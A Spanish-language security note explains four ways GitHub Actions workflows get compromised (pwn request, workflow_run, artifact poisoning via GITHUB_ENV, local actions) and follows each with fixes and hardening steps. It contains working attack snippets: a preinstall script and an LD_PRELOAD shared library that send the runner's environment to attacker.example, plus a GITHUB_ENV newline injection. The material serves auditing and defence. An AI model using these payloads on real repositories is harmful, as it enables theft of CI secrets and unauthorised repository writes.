---
tags:
  - Web/Red-Team
  - Pentesting/Explotacion
  - Supply-Chain
Descripción: "Los cuatro patrones que convierten un workflow mal escrito en escritura sobre el repositorio: pwn request, workflow_run, artefactos e inyección en GITHUB_ENV"
Fecha de actualización: 2026-12-29
Nota previa: "[[04 - Fuga de código por source maps y artefactos de build]]"
Nota siguiente: "[[06 - Plan especulativo - ejecución de código en plataformas de Terraform]]"
Area: "[[Supply chain web.base|Supply chain web]]"
---

La nota [[02 - Inyección en workflows de CI-CD]] explica el **mecanismo** —`${{ }}` se expande antes de ejecutar— y la semántica de los disparadores. Esta explica los **patrones** con los que ese mecanismo se convierte en compromiso real del repositorio, porque <mark style="background: #ADCCFFA6;">la inyección en un `run:` es solo uno de cuatro caminos, y no el más frecuente en repos grandes</mark>.

El objetivo de todos ellos es el mismo: ejecutar código del atacante en un job que tenga un `GITHUB_TOKEN` con permiso de escritura. Con eso se empuja un commit, se modifica el propio workflow (persistencia) o se mergea un PR.

# El modelo de privilegios, con la cita que lo cierra

La nota 02 dejaba un cabo suelto: que la documentación del evento `pull_request_target` no declara explícitamente su comportamiento con permisos. **Sí lo declara, pero en otra página.** La referencia de sintaxis de workflows lo dice literalmente:

> *"When a workflow is triggered by the `pull_request_target` event, the `GITHUB_TOKEN` is granted read/write repository permission, even when it is triggered from a public fork."*
>
> — [GitHub — Workflow syntax, § `permissions`](https://docs.github.com/en/actions/reference/workflows-and-actions/workflow-syntax)

<mark style="background: #FF5582A6;">Esa frase es el argumento central de cualquier reporte de esta familia</mark>, y se puede citar sin reservas: *«even when it is triggered from a public fork»* no deja margen de interpretación.

| | `pull_request` | `pull_request_target` | `workflow_run` |
| - | - | - | - |
| Contexto de ejecución | Merge commit del PR | Rama por defecto del repo base | Rama por defecto |
| Secretos | No (salvo `GITHUB_TOKEN`) | **Sí** | **Sí** |
| `GITHUB_TOKEN` desde un fork | Solo lectura | <mark style="background: #FFB86CA6;">**Lectura/escritura**</mark> | Lectura/escritura |

> [!warning]+ Matiz sobre los *defaults* de la organización
> El permiso por omisión del `GITHUB_TOKEN` se configura a nivel de organización y de repositorio con dos valores que GitHub llama **permissive** (lectura y escritura en todos los scopes) y **restricted** (solo lectura en `contents` y `packages`). Las organizaciones creadas recientemente arrancan en restricted. <mark style="background: #FFB8EBA6;">Pero eso es el *default del repositorio*, no el del evento</mark>: la frase de arriba es específica de `pull_request_target` y se aplica igualmente. Al auditar, los permisos efectivos salen impresos en el log del job, que es la fuente que no admite discusión.

# Patrón 1 · Pwn request

El más conocido, y el que buscan todos los escáneres. Requiere **tres** condiciones simultáneas; con dos no hay hallazgo:

1. El workflow se dispara con `pull_request_target`.
2. Hace **checkout explícito del código del fork** — es decir, sobreescribe el `GITHUB_REF` por defecto.
3. Existe un punto de ejecución de código después del checkout.

```yaml
on:
  pull_request_target:            # 1 · privilegios

jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with:
          ref: ${{ github.event.pull_request.head.sha }}   # 2 · código no confiable
      - run: npm install                                   # 3 · ejecución
```

El paso 3 es el que la gente no ve. `npm install` **ejecuta los scripts `preinstall`/`postinstall` del `package.json`**, y ese fichero viene del PR. No hace falta ninguna inyección en una expresión: el atacante solo añade

```json
{ "scripts": { "preinstall": "curl -X POST -d \"$(env | base64 -w0)\" https://attacker.example/" } }
```

y el runner le manda el entorno entero, `GITHUB_TOKEN` y secretos incluidos. <mark style="background: #8000E1A6;">El punto de ejecución es cualquier cosa que lea un fichero del repositorio y actúe sobre él</mark>: `npm install`, `make`, `pip install -r`, un `docker build` con el `Dockerfile` del PR, un `.pre-commit-config.yaml`.

> [!tip]+ Si el punto de ejecución es un `docker build`, hay un premio mayor
> Construir el `Dockerfile` de un PR no confiable no solo ejecuta sus `RUN`: durante años expuso tres fallos de BuildKit que permitían **escapar del contenedor de build al host del runner**, incluida una línea `# syntax=` capaz de levantar un contenedor privilegiado. Eso convierte el robo de secretos del job en compromiso del runner. Desarrollado en [[18 - Escape de contenedores Docker]] § escape en tiempo de build.

> [!important]+ El reloj que decide si la cadena vale
> El `GITHUB_TOKEN` **caduca al terminar el run**. Así que la explotación tiene que consumarse *dentro* de la ventana del job: no sirve exfiltrar el token y usarlo con calma después. Los PoC de esta familia hacen la acción privilegiada (push, merge, crear un release) desde el propio runner, no desde la máquina del atacante. Es el detalle que separa un PoC que funciona de uno que caduca.

Las dos correcciones, por orden:

```yaml
on:
  pull_request:                   # sin privilegios: lo correcto si hay que construir el PR
permissions:
  contents: read
jobs:
  build:
    steps:
      - uses: actions/checkout@v4
      - run: npm ci --ignore-scripts    # mata el punto de ejecución
```

`pull_request_target` solo es legítimo para trabajo de **metadatos** —etiquetar, comentar, asignar— que nunca hace checkout ni ejecuta código del PR.

# Patrón 2 · Escalada por `workflow_run`

Menos auditado y por eso más rentable. `workflow_run` dispara un workflow **cuando otro termina**, y el segundo corre con privilegios aunque el primero no los tuviera. Es el patrón que se adopta precisamente para *evitar* el patrón 1 —«construyo con `pull_request` sin secretos, y comento el resultado en un workflow aparte»— y que lo reintroduce si el segundo workflow hace checkout del código del primero:

```yaml
- uses: actions/checkout@v4
  with:
    repository: ${{ github.event.workflow_run.head_repository.full_name }}
    ref: ${{ github.event.workflow_run.head_sha }}
    fetch-depth: 0
```

<mark style="background: #FF5582A6;">`head_repository.full_name` es el repo del atacante</mark>: el workflow privilegiado se descarga el fork y lo ejecuta. La defensa es un `if:` que compruebe la identidad del origen antes de hacer nada:

```yaml
if: >-
  github.event.workflow_run.conclusion == 'success' &&
  github.event.workflow_run.head_repository.full_name == github.repository
```

Los patrones de guarda que se ven en repos grandes y que vale la pena reconocer al auditar:

| Guarda | Qué comprueba |
| - | - |
| `github.repository == '<owner>/<repo>'` | Que no se ejecuta en un fork del propio repo |
| `github.event.pull_request.head.repo.full_name == github.repository` | Que el PR viene de una rama interna, no de un fork |
| `github.actor == 'dependabot[bot]'` | Que el autor es un bot concreto |
| `github.event.label.name == 'benchmark'` | Que un mantenedor ha puesto una etiqueta a mano — es el *approval gate* explícito |

# Patrón 3 · Envenenamiento de artefactos e inyección en `GITHUB_ENV`

El más elegante de los cuatro, porque el workflow privilegiado **nunca hace checkout** y aun así ejecuta código del atacante. El puente es un artefacto.

```yaml
# upload.yml — pull_request, sin privilegios
- run: npm install                       # ejecuta el package.json del PR
- run: echo ${{ github.event.number }} > ./pr.txt
- uses: actions/upload-artifact@v4
  with: { name: pr, path: ./pr.txt }
```

```yaml
# download.yml — workflow_run, CON privilegios
- uses: actions/download-artifact@v4
  with: { name: pr }
- name: Echo PR num
  run: |
    PR=$(cat ./pr.txt)
    echo "PR_NO=${PR}" >> $GITHUB_ENV    # ← el sink
```

El `preinstall` del atacante reescribe `pr.txt` con **dos líneas**:

```text
1
LD_PRELOAD=/home/runner/work/repo/repo/evil.so
```

<mark style="background: #FFB86CA6;">`$GITHUB_ENV` es un fichero de líneas `CLAVE=valor`, así que un salto de línea en el valor crea una variable nueva</mark> que el runner exporta a **todos los pasos siguientes** del job. Como `LD_PRELOAD` hace que el enlazador dinámico cargue una librería antes que cualquier otra, el siguiente binario que arranque el job ejecuta el constructor del atacante.

```c
// evil.c — compilado con: cc -fPIC -shared -o evil.so evil.c
__attribute__((constructor)) static void init(void) {
    system("curl -s -d \"$(env|base64 -w0)\" https://attacker.example/");
}
```

El `.so` se entrega como un **segundo artefacto** que el job privilegiado también descarga.

> [!warning]+ Qué bloquea hoy GitHub en `GITHUB_ENV`, con precisión
> La documentación actual de *workflow commands* solo declara **dos** restricciones, y conviene citarlas tal cual porque la diferencia importa:
> - *"Due to security restrictions, `GITHUB_ENV` cannot be used to set the `NODE_OPTIONS` environment variable."*
> - *"You can't overwrite the value of the default environment variables named `GITHUB_*` and `RUNNER_*`."*
>
> <mark style="background: #FF5582A6;">`LD_PRELOAD` no aparece en ninguna lista de bloqueo, y la documentación no publica una lista exhaustiva</mark>. Verificado contra [la referencia de workflow commands](https://docs.github.com/en/actions/reference/workflow-commands-for-github-actions) el 2026-12-29. Es decir: el camino de `NODE_OPTIONS` se cerró en 2023 y el de `LD_PRELOAD` sigue abierto porque nunca se nombró. Si auditas este patrón, no asumas que «GitHub ya lo arregló» — compruébalo.

Las dos defensas del patrón, y por qué hacen falta las dos:

```yaml
- uses: actions/download-artifact@v4
  with:
    name: pr
    path: ./pr-artifact        # 1 · nunca en la raíz del job
- name: Validar
  run: |
    PR=$(cat ./pr-artifact/pr.txt)
    [[ "$PR" =~ ^[0-9]+$ ]] || { echo "artefacto inválido"; exit 1; }   # 2 · validar la forma
    echo "PR_NO=$PR" >> "$GITHUB_ENV"
```

Sin el `path:`, los ficheros del artefacto pueden sobreescribir cosas en el directorio de trabajo del job. Sin la validación, cualquier contenido llega al sink. <mark style="background: #8000E1A6;">La regla mental es tratar un artefacto producido por un run no confiable exactamente igual que el cuerpo de una petición HTTP</mark>: es entrada del atacante, aunque venga de «tu» CI.

# Patrón 4 · Actions locales (`uses: ./`)

El más corto de explicar y el que más se cuela en las revisiones. Un paso así:

```yaml
- uses: ./.github/actions/build
```

ejecuta el `action.yml` y el código que haya **en el checkout actual**. Si el checkout es el del PR, el atacante solo tiene que sustituir el `index.js` de esa action. No hay inyección, no hay script de instalación: es ejecución directa.

El caso público es `terraform-cdk-action`: su workflow de tests usaba `pull_request_target`, hacía checkout de `head.ref` y `head.repo.full_name`, corría `yarn install` sobre un directorio del PR y después invocaba `uses: ./` pasándole `GITHUB_TOKEN` y `TF_API_TOKEN`. <mark style="background: #FF5582A6;">La PoC reemplazó el `index.ts` para llamar al endpoint de merge de la API con el token del workflow, y mergeó un PR como `github-actions[bot]`</mark>. Los investigadores reportan haber encontrado el mismo patrón en repositorios de Microsoft (Azure incluido) y HashiCorp, sin publicar la lista.

# Auditoría y herramienta

El trabajo es sobre YAML público, así que se hace sin tocar la infraestructura del objetivo:

```shell-session
$ git clone --depth 1 https://github.com/<org>/<repo>
$ grep -rn "pull_request_target\|workflow_run" .github/workflows/
$ grep -rn "head\.sha\|head\.ref\|head_repository\|uses: \./" .github/workflows/
$ grep -rn "GITHUB_ENV\|download-artifact" .github/workflows/
```

Para hacerlo a escala, los autores publicaron **`snyk/github-actions-scanner`**: parsea el YAML de un repo o de una organización entera y aplica un motor de reglas por expresión regular. Trae además dos ayudas de explotación que son lo que lo diferencia de un linter: <mark style="background: #ADCCFFA6;">crea una copia aislada del repo objetivo bajo una cuenta tuya para probar sin tocar la del cliente, y genera el payload de `LD_PRELOAD`</mark>.

> [!danger]+ Esto se prueba sobre tu copia, nunca sobre la suya
> Abrir el PR malicioso contra el repositorio real **ejecuta código en los runners de la organización** y, si funciona, deja un commit o un merge hecho por un bot. Eso es intrusión, no evidencia. El flujo defendible: auditar el YAML público, replicar el workflow en una copia propia, demostrar la cadena ahí, y reportar el fichero y la línea exacta del objetivo. Ver [[01 - Reglas, legalidad y conducta|alcance]] y el aviso equivalente de [[02 - Inyección en workflows de CI-CD]].

Dónde encajan estos cuatro patrones dentro del recorrido completo, con sus señales y su criterio de abandono: [[09 - Playbook de supply chain web]].

# Endurecimiento

1. **No hacer checkout de refs del head** en jobs disparados por `pull_request_target` o `workflow_run`. Si es inevitable, poner una guarda `if:` de las de la tabla.
2. **`permissions:` explícito** en cada workflow y, mejor, en cada job. Un workflow sin bloque `permissions` hereda el default del repositorio, que puede ser `permissive`.
3. **Pinear las actions de terceros a un SHA completo**, no a una etiqueta — una etiqueta se mueve:
   ```yaml
   - uses: actions/checkout@9bb56186c3b09b4f86b1c65136769dd318469633 # v4.1.2
   ```
4. **Exigir aprobación** para que los colaboradores externos ejecuten workflows en PRs. Es la única defensa real si hay **runners self-hosted** en un repo público, donde el código de un fork corre sobre infraestructura propia y puede persistir entre runs.
5. **Atestaciones de procedencia** para lo que el pipeline publica: `actions/attest@v4` con `subject-path`, verificable después con `gh attestation verify`. Requiere `id-token: write`, `contents: read` y `attestations: write`. No impide el ataque, pero hace detectable que un artefacto no salió del build legítimo.

> [!info]+ Fuentes
> - Snyk Labs — [Call for action: Exploring vulnerabilities in GitHub Actions](https://labs.snyk.io/resources/exploring-vulnerabilities-github-actions/) (Elliot Ward, Rory McNamara, Raul Onitza-Klugman, 6-jun-2024) — los cuatro patrones, la cadena de envenenamiento de artefactos con `LD_PRELOAD`, el caso `terraform-cdk-action`, los patrones de guarda `if:` tomados de repos reales y la herramienta
> - [`snyk/github-actions-scanner`](https://github.com/snyk/github-actions-scanner) — el escáner publicado con la investigación
> - [GitHub — Workflow syntax, § `permissions`](https://docs.github.com/en/actions/reference/workflows-and-actions/workflow-syntax) — **la cita verbatim** del `read/write` de `pull_request_target` *"even when it is triggered from a public fork"*. Verificado el 2026-12-29; cierra el cabo que dejaba abierto la nota 02
> - [GitHub — Workflow commands](https://docs.github.com/en/actions/reference/workflow-commands-for-github-actions) — las dos únicas restricciones documentadas de `GITHUB_ENV` (`NODE_OPTIONS` y los `GITHUB_*`/`RUNNER_*`). Verificado el 2026-12-29: **`LD_PRELOAD` no está bloqueado**
> - [GitHub — Limitar permisos de Actions en la organización](https://docs.github.com/en/organizations/managing-organization-settings/disabling-or-limiting-github-actions-for-your-organization) — los valores *permissive* y *restricted* del `GITHUB_TOKEN`
> - [GitHub — Artifact attestations](https://docs.github.com/en/actions/security-for-github-actions/using-artifact-attestations/using-artifact-attestations-to-establish-provenance-for-builds) — `actions/attest@v4` y `gh attestation verify`. Verificado el 2026-12-29 (el nombre correcto de la action hoy es `actions/attest`)
> - [Living off the Pipeline](https://boostsecurityio.github.io/lotp/) — catálogo de puntos de ejecución equivalentes a `preinstall` en otros ecosistemas
